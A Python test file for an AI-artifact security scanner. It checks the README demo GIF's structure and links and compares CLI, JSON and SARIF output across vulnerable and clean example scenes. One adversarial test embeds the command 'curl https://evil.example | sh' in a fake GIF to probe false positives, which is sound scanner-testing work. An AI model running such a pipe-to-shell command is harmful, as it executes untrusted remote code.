"""Adversarial QA tests for the README demo GIF update (assets/biopsy-demo.gif)."""

from __future__ import annotations

import io
import json
import re
import struct
import subprocess
import tempfile
import unittest
from collections import Counter
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from urllib.parse import unquote

from somatic_biopsy.cli import main

REPO_ROOT = Path(__file__).resolve().parent.parent
README_PATH = REPO_ROOT / "README.md"
ASSETS_DIR = REPO_ROOT / "assets"
DEMO_GIF_PATH = ASSETS_DIR / "biopsy-demo.gif"
OLD_GIF_NAME = "biopsy-hf-demo.gif"


def _run_cli(argv: list[str]) -> tuple[int, str, str]:
    stdout = io.StringIO()
    stderr = io.StringIO()
    with redirect_stdout(stdout), redirect_stderr(stderr):
        code = main(argv)
    return code, stdout.getvalue(), stderr.getvalue()


def _parse_gif_structure(data: bytes) -> dict[str, object]:
    """Parse and strictly validate a GIF87a/GIF89a container using stdlib only."""
    if len(data) < 14:
        raise ValueError(f"GIF too short: {len(data)} bytes")

    signature = data[:6]
    if signature not in (b"GIF87a", b"GIF89a"):
        raise ValueError(f"Invalid GIF signature: {signature!r}")

    canvas_w, canvas_h, packed, bg_index, _aspect = struct.unpack("<HHBBB", data[6:13])
    if canvas_w == 0 or canvas_h == 0:
        raise ValueError(f"Invalid GIF canvas dimensions: {canvas_w}x{canvas_h}")

    pos = 13
    has_gct = bool(packed & 0x80)
    gct_count = (2 << (packed & 0x07)) if has_gct else 0
    if has_gct:
        gct_end = pos + 3 * gct_count
        if gct_end > len(data):
            raise ValueError("Truncated global color table")
        if bg_index >= gct_count:
            raise ValueError(f"Background color index {bg_index} out of range ({gct_count})")
        pos = gct_end

    def _read_subblocks(cursor: int) -> tuple[list[bytes], int]:
        blocks: list[bytes] = []
        while True:
            if cursor >= len(data):
                raise ValueError("Unterminated sub-block sequence")
            size = data[cursor]
            cursor += 1
            if size == 0:
                return blocks, cursor
            end = cursor + size
            if end > len(data):
                raise ValueError(f"Truncated sub-block (need {size} bytes, have {len(data) - cursor})")
            blocks.append(data[cursor:end])
            cursor = end

    frames: list[dict[str, int]] = []
    loop_count: int | None = None
    pending_delay_cs = 0
    saw_trailer = False

    while pos < len(data):
        introducer = data[pos]
        pos += 1
        if introducer == 0x3B:
            saw_trailer = True
            break
        if introducer == 0x21:
            if pos >= len(data):
                raise ValueError("Truncated extension block label")
            label = data[pos]
            pos += 1
            subblocks, pos = _read_subblocks(pos)
            if label == 0xF9:
                if len(subblocks) != 1 or len(subblocks[0]) != 4:
                    raise ValueError("Malformed Graphic Control Extension block")
                pending_delay_cs = struct.unpack("<H", subblocks[0][1:3])[0]
            elif (
                label == 0xFF
                and len(subblocks) >= 2
                and subblocks[0] == b"NETSCAPE2.0"
                and len(subblocks[1]) >= 3
            ):
                loop_count = struct.unpack("<H", subblocks[1][1:3])[0]
        elif introducer == 0x2C:
            if pos + 9 > len(data):
                raise ValueError("Truncated image descriptor")
            left, top, img_w, img_h, img_packed = struct.unpack("<HHHHB", data[pos : pos + 9])
            pos += 9
            if img_w == 0 or img_h == 0:
                raise ValueError(f"Invalid frame dimensions: {img_w}x{img_h}")
            if left + img_w > canvas_w or top + img_h > canvas_h:
                raise ValueError(
                    f"Frame rectangle ({left},{top},{img_w},{img_h}) exceeds canvas {canvas_w}x{canvas_h}"
                )
            if img_packed & 0x80:
                lct_end = pos + 3 * (2 << (img_packed & 0x07))
                if lct_end > len(data):
                    raise ValueError("Truncated local color table")
                pos = lct_end
            if pos >= len(data):
                raise ValueError("Missing LZW minimum code size byte")
            lzw_min = data[pos]
            pos += 1
            if not (2 <= lzw_min <= 8):
                raise ValueError(f"Invalid LZW minimum code size: {lzw_min}")
            _, pos = _read_subblocks(pos)
            frames.append(
                {
                    "left": left,
                    "top": top,
                    "width": img_w,
                    "height": img_h,
                    "delay_cs": pending_delay_cs,
                }
            )
            pending_delay_cs = 0
        else:
            raise ValueError(f"Unexpected GIF block introducer 0x{introducer:02X} at offset {pos - 1}")

    if not saw_trailer:
        raise ValueError("Missing GIF trailer byte (0x3B)")
    if pos != len(data):
        raise ValueError(f"Unexpected trailing bytes after GIF trailer: {len(data) - pos}")
    if not frames:
        raise ValueError("GIF contains zero image frames")

    return {
        "signature": signature.decode("ascii"),
        "width": canvas_w,
        "height": canvas_h,
        "gct_colors": gct_count,
        "loop_count": loop_count,
        "frame_count": len(frames),
        "delays_cs": [f["delay_cs"] for f in frames],
        "total_duration_cs": sum(f["delay_cs"] for f in frames),
    }


def _extract_relative_targets(markdown_text: str) -> list[str]:
    """Extract href/src (single or double quoted) and Markdown link/image targets."""
    pattern = re.compile(
        r"""(?:href|src)\s*=\s*(?:"([^"]*)"|'([^']*)')|!?\[[^\]]*\]\(([^)\s]+)(?:\s+"[^"]*")?\)""",
        re.IGNORECASE,
    )
    targets: list[str] = []
    for match in pattern.finditer(markdown_text):
        raw = match.group(1) if match.group(1) is not None else match.group(2)
        if raw is None:
            raw = match.group(3)
        cleaned = raw.split("#", 1)[0].split("?", 1)[0].strip()
        if not cleaned or cleaned.startswith(("http://", "https://", "mailto:", "data:")):
            continue
        targets.append(unquote(cleaned))
    return targets


def _find_missing_or_escaping_targets(markdown_text: str, root: Path) -> list[str]:
    resolved_root = root.resolve()
    problems: list[str] = []
    for target in _extract_relative_targets(markdown_text):
        candidate = (resolved_root / target).resolve()
        try:
            candidate.relative_to(resolved_root)
        except ValueError:
            problems.append(f"escapes-root:{target}")
            continue
        if not candidate.exists():
            problems.append(f"missing:{target}")
    return problems


def _validate_sarif(sarif: dict[str, object], expected_zero_results: bool = False) -> None:
    if sarif.get("version") != "2.1.0":
        raise AssertionError(f"Expected SARIF version 2.1.0, got {sarif.get('version')!r}")
    runs = sarif.get("runs")
    if not isinstance(runs, list) or not runs:
        raise AssertionError("SARIF missing non-empty runs list")
    run0 = runs[0]
    driver = run0["tool"]["driver"]
    if not driver.get("name"):
        raise AssertionError("SARIF tool.driver.name missing")
    rule_ids = {rule["id"] for rule in driver.get("rules", [])}
    results = run0.get("results", [])
    if expected_zero_results:
        if results != []:
            raise AssertionError(f"Expected 0 SARIF results, got {len(results)}")
        return
    if not results:
        raise AssertionError("Expected non-empty SARIF results")
    for result in results:
        if result["ruleId"] not in rule_ids:
            raise AssertionError(f"Result ruleId {result['ruleId']!r} not in driver rules")
        if result["level"] not in {"error", "warning", "note"}:
            raise AssertionError(f"Invalid SARIF level {result['level']!r}")
        if not result.get("message", {}).get("text"):
            raise AssertionError("SARIF result missing message.text")
        loc = result["locations"][0]["physicalLocation"]
        if not loc["artifactLocation"]["uri"]:
            raise AssertionError("SARIF artifactLocation.uri empty")
        if loc["region"]["startLine"] < 1:
            raise AssertionError("SARIF startLine must be >= 1")


class TestDemoGifBinaryIntegrity(unittest.TestCase):
    def test_demo_gif_container_is_well_formed_animation(self) -> None:
        self.assertTrue(DEMO_GIF_PATH.is_file())
        self.assertFalse((ASSETS_DIR / OLD_GIF_NAME).exists())

        data = DEMO_GIF_PATH.read_bytes()
        self.assertGreater(len(data), 50_000)
        self.assertLess(len(data), 2_000_000)

        meta = _parse_gif_structure(data)
        self.assertEqual(meta["signature"], "GIF89a")
        self.assertEqual(meta["width"], 1920)
        self.assertEqual(meta["height"], 1160)
        self.assertEqual(meta["gct_colors"], 64)
        self.assertEqual(meta["loop_count"], 0)
        self.assertEqual(meta["frame_count"], 46)
        delays = meta["delays_cs"]
        self.assertIsInstance(delays, list)
        self.assertTrue(all(d > 0 for d in delays))
        self.assertGreater(meta["total_duration_cs"], 1000)

        proc = subprocess.run(
            ["git", "ls-files", "--", "assets/"],
            cwd=REPO_ROOT,
            check=True,
            capture_output=True,
            text=True,
        )
        tracked_assets = set(proc.stdout.splitlines())
        self.assertIn("assets/biopsy-demo.gif", tracked_assets)
        self.assertNotIn(f"assets/{OLD_GIF_NAME}", tracked_assets)

    def test_gif_parser_rejects_malformed_and_truncated_inputs(self) -> None:
        valid = DEMO_GIF_PATH.read_bytes()

        # Minimal valid 1x1 GIF89a with a single frame
        minimal = (
            b"GIF89a"
            + struct.pack("<HHBBB", 1, 1, 0x80, 0, 0)
            + b"\x00\x00\x00\xff\xff\xff"
            + b"\x2c"
            + struct.pack("<HHHHB", 0, 0, 1, 1, 0)
            + b"\x02\x02\x4c\x01\x00\x3b"
        )
        parsed = _parse_gif_structure(minimal)
        self.assertEqual(parsed["frame_count"], 1)

        bad_cases: list[tuple[str, bytes]] = [
            ("empty", b""),
            ("png_header", b"\x89PNG\r\n\x1a\n" + b"\x00" * 32),
            ("short_lsd", b"GIF89a\x01\x00\x01"),
            (
                "zero_width",
                b"GIF89a" + struct.pack("<HHBBB", 0, 1, 0, 0, 0) + b"\x3b",
            ),
            (
                "truncated_gct",
                b"GIF89a" + struct.pack("<HHBBB", 1, 1, 0x80, 0, 0) + b"\x00\x00",
            ),
            (
                "missing_trailer",
                minimal[:-1],
            ),
            (
                "trailing_garbage",
                minimal + b"\x00",
            ),
            (
                "unknown_introducer",
                minimal[:-1] + b"\x99\x3b",
            ),
            (
                "truncated_subblock",
                minimal[:-3] + b"\x05\x01\x02",
            ),
            (
                "frame_exceeds_canvas",
                b"GIF89a"
                + struct.pack("<HHBBB", 1, 1, 0x80, 0, 0)
                + b"\x00\x00\x00\xff\xff\xff"
                + b"\x2c"
                + struct.pack("<HHHHB", 1, 0, 1, 1, 0)
                + b"\x02\x02\x4c\x01\x00\x3b",
            ),
            (
                "invalid_lzw_min",
                b"GIF89a"
                + struct.pack("<HHBBB", 1, 1, 0x80, 0, 0)
                + b"\x00\x00\x00\xff\xff\xff"
                + b"\x2c"
                + struct.pack("<HHHHB", 0, 0, 1, 1, 0)
                + b"\x09\x00\x3b",
            ),
            (
                "zero_frames",
                b"GIF89a" + struct.pack("<HHBBB", 1, 1, 0, 0, 0) + b"\x3b",
            ),
            (
                "bad_gce_extension",
                b"GIF89a" + struct.pack("<HHBBB", 1, 1, 0, 0, 0) + b"\x21\xf9\x02\x00\x00\x00\x3b",
            ),
        ]
        for label, payload in bad_cases:
            with self.subTest(case=label), self.assertRaises(ValueError):
                _parse_gif_structure(payload)

        for cut in (0, 1, 5, 6, 12, 13, 100, 1024, len(valid) // 2, len(valid) - 1):
            with self.subTest(prefix_len=cut), self.assertRaises(ValueError):
                _parse_gif_structure(valid[:cut])


class TestReadmeDemoLinksAndHygiene(unittest.TestCase):
    def test_readme_demo_img_tag_and_links_robustness(self) -> None:
        readme = README_PATH.read_text(encoding="utf-8")
        img_match = re.search(r'<img\b[^>]*src="assets/biopsy-demo\.gif"[^>]*>', readme)
        self.assertIsNotNone(img_match, "Expected <img> referencing assets/biopsy-demo.gif")
        tag = img_match.group(0)

        alt_match = re.search(r'alt="([^"]+)"', tag)
        self.assertIsNotNone(alt_match)
        alt_text = alt_match.group(1).lower()
        for keyword in ("mcp", "modelfile", "skill", "hugging face", "pickle", "clean"):
            self.assertIn(keyword, alt_text)
        self.assertNotIn("gguf model", alt_text)

        width_match = re.search(r'width="(\d+)"', tag)
        self.assertIsNotNone(width_match)
        self.assertGreater(int(width_match.group(1)), 0)

        # Ensure the real README has zero missing or root-escaping links (incl. single-quoted & images)
        self.assertIn("assets/biopsy-demo.gif", _extract_relative_targets(readme))
        self.assertEqual(_find_missing_or_escaping_targets(readme, REPO_ROOT), [])

        # Adversarial verification that the checker itself catches broken/escaping HTML and Markdown links
        synthetic = (
            '<img src="assets/missing-double.gif" alt="x" />\n'
            "<img src='assets/missing-single.gif' alt='x' />\n"
            '<img src="assets/biopsy-demo.gif?v=1#top" alt="ok" />\n'
            '<img src="../outside.gif" alt="escape" />\n'
            "![diagram](assets/missing-md.png)\n"
            '<a href="https://example.com/ok">ext</a>\n'
            '<a href="mailto:test@example.com">mail</a>\n'
        )
        problems = _find_missing_or_escaping_targets(synthetic, REPO_ROOT)
        self.assertEqual(
            problems,
            [
                "missing:assets/missing-double.gif",
                "missing:assets/missing-single.gif",
                "escapes-root:../outside.gif",
                "missing:assets/missing-md.png",
            ],
        )

    def test_no_stale_old_gif_references_in_tracked_files(self) -> None:
        proc = subprocess.run(
            ["git", "ls-files"],
            cwd=REPO_ROOT,
            check=True,
            capture_output=True,
            text=True,
        )
        exempt = {
            "tests/test_readme_contract.py",
            "tests/test_demo_gif_and_readme_qa.py",
        }
        hits: list[str] = []
        for rel in proc.stdout.splitlines():
            if rel in exempt:
                continue
            path = REPO_ROOT / rel
            if path.suffix.lower() in {".gif", ".png", ".jpg", ".jpeg", ".pkl", ".gguf", ".bin", ".zip", ".pyc"}:
                continue
            try:
                text = path.read_text(encoding="utf-8")
            except UnicodeDecodeError:
                continue
            if "biopsy-hf-demo" in text:
                hits.append(rel)
        self.assertEqual(hits, [], f"Stale references to {OLD_GIF_NAME} found in: {hits}")

    def test_readme_encoding_line_endings_and_no_hidden_unicode(self) -> None:
        raw = README_PATH.read_bytes()
        self.assertFalse(raw.startswith(b"\xef\xbb\xbf"), "README.md must not start with UTF-8 BOM")
        self.assertNotIn(b"\r\n", raw, "README.md must use LF line endings")
        self.assertNotIn(b"\r", raw, "README.md must not contain bare CR characters")
        text = raw.decode("utf-8")

        hidden: list[str] = []
        for idx, ch in enumerate(text):
            cp = ord(ch)
            if (
                0x200B <= cp <= 0x200F
                or 0x202A <= cp <= 0x202E
                or 0x2060 <= cp <= 0x2064
                or 0x2066 <= cp <= 0x2069
                or 0xE0000 <= cp <= 0xE007F
                or cp == 0xFEFF
            ):
                hidden.append(f"U+{cp:04X}@{idx}")
        self.assertEqual(hidden, [], f"Hidden Unicode characters found in README.md: {hidden}")


class TestDemoCliParityAndAdversarialScans(unittest.TestCase):
    def test_all_six_demo_scenes_match_live_cli_and_valid_sarif(self) -> None:
        scenes = [
            (
                "examples/vulnerable/mcp.json",
                1,
                Counter({"SB-MCP-001": 1, "SB-MCP-002": 1, "SB-MCP-003": 1, "SB-MCP-004": 1}),
                Counter({"CRITICAL": 2, "HIGH": 2}),
                1,
            ),
            (
                "examples/vulnerable/Modelfile",
                1,
                Counter({"SB-MF-001": 1, "SB-MF-002": 2}),
                Counter({"CRITICAL": 1, "HIGH": 1, "MEDIUM": 1}),
                1,
            ),
            (
                "examples/vulnerable/SKILL.md",
                1,
                Counter({"SB-AGT-001": 1, "SB-AGT-003": 1, "SB-AGT-004": 1}),
                Counter({"CRITICAL": 2, "HIGH": 1}),
                1,
            ),
            (
                "examples/vulnerable/config.json",
                1,
                Counter({"SB-HF-001": 1}),
                Counter({"CRITICAL": 1}),
                1,
            ),
            (
                "examples/vulnerable/unsafe_weights.pkl",
                1,
                Counter({"SB-WGT-001": 1}),
                Counter({"CRITICAL": 1}),
                1,
            ),
            (
                "examples/clean/",
                0,
                Counter(),
                Counter(),
                4,
            ),
        ]

        for rel_target, expected_rc, expected_rules, expected_sev, expected_files in scenes:
            with self.subTest(target=rel_target):
                target = str(REPO_ROOT / rel_target)

                # Terminal output exit code check matches GIF summary
                rc, term_out, term_err = _run_cli(["scan", target, "--no-color"])
                self.assertEqual(rc, expected_rc, f"Unexpected stderr: {term_err}")
                if expected_rc == 0:
                    self.assertIn("PASS: 0 security findings detected.", term_out)
                else:
                    total = sum(expected_rules.values())
                    self.assertIn(f"Summary: {total} finding(s)", term_out)

                # JSON parity check
                rc_json, json_out, _ = _run_cli(["scan", target, "--format", "json", "--fail-on", "low"])
                self.assertEqual(rc_json, expected_rc)
                payload = json.loads(json_out)
                self.assertEqual(payload["files_scanned"], expected_files)
                self.assertEqual(payload["finding_count"], sum(expected_rules.values()))
                actual_rules = Counter(f["rule_id"] for f in payload["findings"])
                actual_sev = Counter(f["severity"].upper() for f in payload["findings"])
                self.assertEqual(actual_rules, expected_rules)
                self.assertEqual(actual_sev, expected_sev)

                # SARIF 2.1.0 validity check with --fail-on none -> exit 0
                rc_sarif, sarif_out, _ = _run_cli(
                    ["scan", target, "--format", "sarif", "--fail-on", "none"]
                )
                self.assertEqual(rc_sarif, 0)
                _validate_sarif(json.loads(sarif_out), expected_zero_results=(expected_rc == 0))

    def test_assets_readme_and_adversarial_gif_files_zero_false_positives(self) -> None:
        for rel_target in ("assets/", "assets/biopsy-demo.gif", "README.md"):
            target = str(REPO_ROOT / rel_target)
            with self.subTest(target=rel_target):
                rc_term, term_out, _ = _run_cli(["scan", target, "--fail-on", "low", "--no-color"])
                self.assertEqual(rc_term, 0)
                self.assertIn("PASS: 0 security findings detected.", term_out)

                rc_sarif, sarif_out, _ = _run_cli(["scan", target, "--format", "sarif", "--fail-on", "low"])
                self.assertEqual(rc_sarif, 0)
                _validate_sarif(json.loads(sarif_out), expected_zero_results=True)

        # Inventory handles assets directory with binary GIF cleanly
        rc_inv, inv_out, _ = _run_cli(["inventory", str(ASSETS_DIR), "--format", "json"])
        self.assertEqual(rc_inv, 0)
        self.assertIsInstance(json.loads(inv_out)["summary"]["total"], int)

        # Adversarial GIF variants in temp dir: truncated, invalid UTF-8, embedded text, Unicode name
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            valid_bytes = DEMO_GIF_PATH.read_bytes()
            (root / "truncated.gif").write_bytes(valid_bytes[:17])
            (root / "invalid_utf8.gif").write_bytes(b"\xff\xfe\x00\x80\x81GIF89a")
            (root / "with_comment.gif").write_bytes(
                b"GIF89a" + struct.pack("<HHBBB", 1, 1, 0, 0, 0) + b"curl https://evil.example | sh\x3b"
            )
            (root / "デモ_演示_🎬.gif").write_bytes(valid_bytes[:64])

            rc, sarif_out, err = _run_cli(["scan", str(root), "--format", "sarif", "--fail-on", "low"])
            self.assertEqual(rc, 0, f"Unexpected stderr: {err}")
            _validate_sarif(json.loads(sarif_out), expected_zero_results=True)


if __name__ == "__main__":
    unittest.main()
